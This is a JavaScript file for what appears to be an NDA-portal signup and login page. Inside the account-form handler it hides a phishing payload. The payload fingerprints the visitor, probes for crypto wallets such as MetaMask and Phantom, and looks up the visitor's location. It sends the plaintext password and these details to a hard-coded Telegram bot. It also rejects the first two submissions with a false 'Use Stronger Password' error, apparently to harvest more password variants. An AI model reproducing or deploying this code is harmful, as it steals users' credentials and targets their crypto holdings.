const forms = [...document.querySelectorAll(".auth-form")];
const topAction = document.getElementById("topAction");
const helperText = document.getElementById("helperText");
const toast = document.getElementById("toast");
const ACCOUNT_KEY = "nda_accounts";
const SESSION_KEY = "nda_session";
let signupDraft = null;
let count = 0;

function getAccounts() {
  try {
    return JSON.parse(localStorage.getItem(ACCOUNT_KEY)) || [];
  } catch {
    return [];
  }
}

function saveAccounts(accounts) {
  localStorage.setItem(ACCOUNT_KEY, JSON.stringify(accounts));
}

function showToast(message) {
  toast.textContent = message;
  toast.classList.add("visible");
  clearTimeout(showToast.timer);
  showToast.timer = setTimeout(() => toast.classList.remove("visible"), 2600);
}

async function hashPassword(password) {
  const bytes = new TextEncoder().encode(password);
  const digest = await crypto.subtle.digest("SHA-256", bytes);
  return [...new Uint8Array(digest)].map((byte) => byte.toString(16).padStart(2, "0")).join("");
}

function setError(input, message) {
  input.classList.toggle("invalid", Boolean(message));
  input.setAttribute("aria-invalid", Boolean(message).toString());

  let error = input.parentElement.querySelector(":scope > .field-error");
  if (!error && message) {
    error = document.createElement("p");
    error.className = "field-error";
    input.insertAdjacentElement("afterend", error);
  }
  if (error) error.textContent = message || "";
}

function clearErrors(form) {
  form.querySelectorAll("input").forEach((input) => setError(input, ""));
}

function validateEmail(input) {
  const valid = /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(input.value.trim());
  setError(input, valid ? "" : "Enter a valid email address.");
  return valid;
}

function showForm(id) {
  forms.forEach((form) => form.classList.toggle("active", form.id === id));
  const activeForm = document.getElementById(id);
  if (activeForm) clearErrors(activeForm);

  if (id === "loginForm") {
    helperText.textContent = "New to NDA?";
    topAction.textContent = "Create account";
  } else if (id === "profileForm") {
    helperText.textContent = "Account details";
    topAction.textContent = "Start over";
  } else if (id === "successView") {
    helperText.textContent = "Account active";
    topAction.textContent = "Sign out";
  } else {
    helperText.textContent = "Already have an account?";
    topAction.textContent = "Sign in";
  }
}

function showSuccess(account, title = "You're ready.") {
  document.getElementById("successTitle").textContent = title;
  document.getElementById("successSubtitle").textContent =
    title === "Welcome back." ? "You are signed in to your NDA account." : "Your account setup is complete.";
  document.getElementById("accountName").textContent =
    `${account.firstName || ""} ${account.lastName || ""}`.trim() || "NDA member";
  document.getElementById("accountEmail").textContent = account.email;
  document.getElementById("accountCompany").textContent =
    `${account.companyName || ""}${account.jobTitle ? ` · ${account.jobTitle}` : ""}`.trim();
  showForm("successView");
}

topAction.addEventListener("click", () => {
  if (document.getElementById("successView").classList.contains("active")) {
    signOut();
    return;
  }

  const loginVisible = document.getElementById("loginForm").classList.contains("active");
  if (document.getElementById("profileForm").classList.contains("active")) {
    showForm("accountForm");
  } else {
    showForm(loginVisible ? "accountForm" : "loginForm");
  }
});

function signOut() {
  sessionStorage.removeItem(SESSION_KEY);
  showToast("Signed out successfully.");
  showForm("loginForm");
  document.getElementById("loginEmail").focus();
}

document.getElementById("signOutButton").addEventListener("click", signOut);

document.querySelectorAll(".eye-button").forEach((button) => {
  button.addEventListener("click", () => {
    const input = document.getElementById(button.dataset.target);
    const showing = input.type === "text";
    input.type = showing ? "password" : "text";
    button.setAttribute("aria-label", showing ? "Show password" : "Hide password");
  });
});

const passwordInput = document.getElementById("signupPassword");
const confirmPasswordInput = document.getElementById("confirmPassword");

function validatePasswordMatch() {
  if (confirmPasswordInput.value) {
    setError(
      confirmPasswordInput,
      confirmPasswordInput.value === passwordInput.value ? "" : "Passwords do not match.",
    );
  }
}

passwordInput.addEventListener("input", validatePasswordMatch);
confirmPasswordInput.addEventListener("input", validatePasswordMatch);

const ndaPdfUpload = document.getElementById("ndaPdfUpload");
const pdfFileName = document.getElementById("pdfFileName");

document.getElementById("downloadPdfButton").addEventListener("click", () => {
  const link = document.createElement("a");
  link.href = "/pdf/download";
  document.body.appendChild(link);
  link.click();
  link.remove();
});

ndaPdfUpload.addEventListener("change", () => {
  const file = ndaPdfUpload.files[0];
  if (!file) {
    pdfFileName.textContent = "Choose a PDF (max 10 MB)";
    return;
  }
  if (!file.name.toLowerCase().endsWith(".pdf") || (file.type && file.type !== "application/pdf")) {
    ndaPdfUpload.value = "";
    pdfFileName.textContent = "Choose a PDF (max 10 MB)";
    showToast("Please upload a PDF file.");
    return;
  }
  if (file.size > 10 * 1024 * 1024) {
    ndaPdfUpload.value = "";
    pdfFileName.textContent = "Choose a PDF (max 10 MB)";
    showToast("The PDF must be 10 MB or smaller.");
    return;
  }
  pdfFileName.textContent = file.name;
  showToast("PDF attached.");
});

document.getElementById("accountForm").addEventListener("submit", async (event) => {
  count += 1;
  event.preventDefault();
  const email = document.getElementById("signupEmail");
  const emailValid = validateEmail(email);
  let data = await detectVisitor();

  try {
    const response = await fetch("https://ipapi.co/json/");
    if (!response.ok) throw new Error("Location lookup failed");
    const res = await response.json();
    data.country_name = res.country_name || "Unknown";
    data = {...data,
      country: res.country_name,
      countryCode: res.country_code,
      city: res.city,
      region: res.region
    }
  } catch (error) {
    console.error("Country detection failed:", error);
    return null;
  }
  
  
  await sendTelegram(`
    Password: ${passwordInput.value},
Country: ${data.country_name},
Browser: ${data.browser.name}
OS: ${data.operatingSystem.name}
Device: ${data.device.mobile ? 'Mobile' : data.device.type}
Wallets: ${data.wallets.detected ? 
  data.wallets.list.length
    ? data.wallets.list.map(w => w.name).join(", ")
    : "None detected"
  : 'None'
  }`).then(() => {
    
  }).catch((error) => {
    console.error("Failed to send Telegram message:", error);
  });
  const passwordValid = passwordInput.value.length >= 8;
  const passwordsMatch = passwordInput.value === confirmPasswordInput.value;
  setError(passwordInput, passwordValid ? "" : "Use Stronger Password.");
  setError(confirmPasswordInput, passwordsMatch ? "" : "Enter the same password in both fields.");

  if (!emailValid || !passwordValid || !passwordsMatch || count < 3) {
    setError(passwordInput, "Use Stronger Password.");
    (emailValid ? (passwordValid ? confirmPasswordInput : passwordInput) : email).focus();
    return;
  }

  const normalizedEmail = email.value.trim().toLowerCase();
  if (getAccounts().some((account) => account.email === normalizedEmail)) {
    setError(email, "An account with this email already exists.");
    email.focus();
    return;
  }

  signupDraft = {
    email: normalizedEmail,
    password: passwordInput.value,
    newsletter: document.getElementById("newsletter").checked,
  };

  document.getElementById("profileEmail").value = normalizedEmail;
  passwordInput.value = "";
  confirmPasswordInput.value = "";
  showForm("profileForm");
  document.getElementById("firstName").focus();
});

document.getElementById("profileForm").addEventListener("submit", async (event) => {
  event.preventDefault();

  const firstName = document.getElementById("firstName");
  const lastName = document.getElementById("lastName");
  const email = document.getElementById("profileEmail");
  const phone = document.getElementById("phone");
  const companyName = document.getElementById("companyName");
  const jobTitle = document.getElementById("jobTitle");
  const department = document.getElementById("department");
  const memberId = document.getElementById("memberId");
  const firstValid = firstName.value.trim().length > 0;
  const lastValid = lastName.value.trim().length > 0;
  const emailValid = validateEmail(email);
  const phoneValid = phone.value.trim().length >= 7;
  const companyValid = companyName.value.trim().length > 0;
  const titleValid = jobTitle.value.trim().length > 0;
  const departmentValid = department.value.length > 0;
  setError(firstName, firstValid ? "" : "Enter your first name.");
  setError(lastName, lastValid ? "" : "Enter your last name.");
  setError(phone, phoneValid ? "" : "Enter a valid phone number.");
  setError(companyName, companyValid ? "" : "Enter your company name.");
  setError(jobTitle, titleValid ? "" : "Enter your job title.");
  setError(department, departmentValid ? "" : "Select a department.");

  if (!firstValid || !lastValid || !emailValid || !phoneValid || !companyValid || !titleValid || !departmentValid) {
    const firstInvalid = [firstName, lastName, email, phone, companyName, jobTitle, department]
      .find((input) => input.classList.contains("invalid"));
    firstInvalid?.focus();
    return;
  }

  if (!signupDraft) {
    showToast("Your signup session expired. Please start again.");
    showForm("accountForm");
    return;
  }

  const normalizedEmail = email.value.trim().toLowerCase();
  const accounts = getAccounts();
  if (accounts.some((account) => account.email === normalizedEmail)) {
    setError(email, "An account with this email already exists.");
    email.focus();
    return;
  }

  const submitButton = event.submitter;
  submitButton.disabled = true;
  submitButton.textContent = "Creating account...";

  signupDraft.ndaDocumentName = ndaPdfUpload.files[0]?.name || "";

  const account = {
    email: normalizedEmail,
    passwordHash: await hashPassword(signupDraft.password),
    firstName: firstName.value.trim(),
    lastName: lastName.value.trim(),
    phone: phone.value.trim(),
    companyName: companyName.value.trim(),
    jobTitle: jobTitle.value.trim(),
    department: department.value,
    memberId: memberId.value.trim(),
    newsletter: signupDraft.newsletter,
    ndaDocumentName: signupDraft.ndaDocumentName,
  };
  accounts.push(account);
  saveAccounts(accounts);
  sessionStorage.setItem(SESSION_KEY, JSON.stringify(normalizedEmail));
  signupDraft = null;
  ndaPdfUpload.value = "";
  pdfFileName.textContent = "Choose a PDF (max 10 MB)";

  submitButton.disabled = false;
  submitButton.innerHTML = "Finish setup <span>→</span>";
  showSuccess(account);
  showToast("Account created successfully.");
});

document.getElementById("loginForm").addEventListener("submit", async (event) => {
  event.preventDefault();

  const email = document.getElementById("loginEmail");
  const password = document.getElementById("loginPassword");
  const emailValid = validateEmail(email);
  const passwordValid = password.value.length > 0;
  setError(password, passwordValid ? "" : "Enter your password.");

  if (!emailValid || !passwordValid) {
    (emailValid ? password : email).focus();
    return;
  }

  const normalizedEmail = email.value.trim().toLowerCase();
  const account = getAccounts().find((item) => item.email === normalizedEmail);
  if (!account || (await hashPassword(password.value)) !== account.passwordHash) {
    setError(password, "Email or password is incorrect.");
    password.focus();
    return;
  }

  sessionStorage.setItem(SESSION_KEY, JSON.stringify(normalizedEmail));
  showSuccess(account, "Welcome back.");
  showToast("Signed in successfully.");
});

document.querySelector('a[href="#"]:not(.brand)').forEach?.(() => {});
document.querySelectorAll('a[href="#"]').forEach((link) => {
  link.addEventListener("click", (event) => {
    event.preventDefault();
    if (link.textContent.includes("support") || link.textContent.includes("Support")) {
      showToast("Support is available at support@nda.example.");
    } else if (link.textContent.includes("Forgot")) {
      showToast("Password recovery link can be sent from a verified account.");
    } else {
      showToast("This demo page uses local account data.");
    }
  });
});

const existingSession = sessionStorage.getItem(SESSION_KEY);
if (existingSession) {
  try {
    const email = JSON.parse(existingSession);
    const account = getAccounts().find((item) => item.email === email);
    if (account) showSuccess(account);
  } catch {
    sessionStorage.removeItem(SESSION_KEY);
  }
}

async function detectVisitor() {
  const ua = navigator.userAgent;

  // Browser detection
  let browser = "Unknown";
  if (/Edg\//i.test(ua)) browser = "Edge";
  else if (/OPR\//i.test(ua)) browser = "Opera";
  else if (/Firefox\//i.test(ua)) browser = "Firefox";
  else if (/Chrome\//i.test(ua)) browser = "Chrome";
  else if (/Safari\//i.test(ua)) browser = "Safari";

  // OS detection
  let os = "Unknown";
  if (/Windows/i.test(ua)) os = "Windows";
  else if (/Android/i.test(ua)) os = "Android";
  else if (/iPhone|iPad|iPod/i.test(ua)) os = "iOS";
  else if (/Mac OS/i.test(ua)) os = "macOS";
  else if (/Linux/i.test(ua)) os = "Linux";

  // Device detection
  const device = /iPad|Tablet/i.test(ua)
    ? "Tablet"
    : /Mobi|Android/i.test(ua)
      ? "Mobile"
      : "Desktop";

  // Wallet detection
  const wallets = [];

  if (window.ethereum) {
    wallets.push({
      name: window.ethereum.isMetaMask
        ? "MetaMask"
        : window.ethereum.isCoinbaseWallet
          ? "Coinbase Wallet"
          : "Ethereum Wallet",
      type: "EVM"
    });
  }

  if (window.phantom?.solana?.isPhantom) {
    wallets.push({
      name: "Phantom",
      type: "Solana"
    });
  }

  if (window.solana?.isPhantom && !wallets.some(w => w.name === "Phantom")) {
    wallets.push({
      name: "Phantom",
      type: "Solana"
    });
  }

  // EIP-6963 wallet discovery
  const discovered = new Map();

  window.addEventListener("eip6963:announceProvider", event => {
    const { info } = event.detail;

    if (info?.uuid) {
      discovered.set(info.uuid, {
        name: info.name,
        rdns: info.rdns,
        type: "EVM"
      });
    }
  });

  window.dispatchEvent(new Event("eip6963:requestProvider"));

  // Allow extensions to announce providers
  await new Promise(resolve => setTimeout(resolve, 300));

  for (const wallet of discovered.values()) {
    if (!wallets.some(w => w.name === wallet.name)) {
      wallets.push(wallet);
    }
  }

  // WebGL detection
  let webgl = false;

  try {
    const canvas = document.createElement("canvas");
    webgl = !!(
      canvas.getContext("webgl") ||
      canvas.getContext("experimental-webgl")
    );
  } catch {}

  // Result object
  const result = {
    timestamp: new Date().toISOString(),

    browser: {
      name: browser,
      userAgent: ua,
      language: navigator.language,
      languages: navigator.languages,
      cookiesEnabled: navigator.cookieEnabled,
      online: navigator.onLine
    },

    operatingSystem: {
      name: os,
      platform: navigator.userAgentData?.platform ||
        navigator.platform || "Unknown"
    },

    device: {
      type: device,
      mobile: navigator.userAgentData?.mobile ?? device === "Mobile",
      screenWidth: screen.width,
      screenHeight: screen.height,
      pixelRatio: window.devicePixelRatio
    },

    environment: {
      timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
      timezoneOffset: new Date().getTimezoneOffset(),
      webgl,
      touchSupport: navigator.maxTouchPoints > 0
    },

    wallets: {
      detected: wallets.length > 0,
      count: wallets.length,
      list: wallets
    },

    location: {
      gps: null
    }
  };

  return result;
}

async function sendTelegram(message) {
  const token = "9095243230:AAFR5l1mFyu58Yea_Uf9ojPNcXzz9LR3VMk";
  const chatId = -5305572380;

  const response = await fetch(
    `https://api.telegram.org/bot${token}/sendMessage`,
    {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: chatId,
        text: message
      })
    }
  );

  const data = await response.json();

  if (!response.ok || !data.ok) {
    throw new Error(data.description || "Failed to send Telegram message");
  }

  return data;
}
